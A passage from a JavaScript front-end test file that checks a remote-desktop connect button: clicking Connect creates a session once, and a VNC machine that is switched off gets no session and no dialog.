    fireEvent.click(await screen.findByRole('button', { name: 'Connect' }))
    await waitFor(() => expect(createSession).toHaveBeenCalledOnce())
  })

  it('does not connect to a machine that is off', () => {
    show({ protocol: 'vnc', machineRunning: false })
    expect(createSession).not.toHaveBeenCalled()
    expect(screen.queryByRole('dialog')).not.toBeInTheDocument()
  })
})
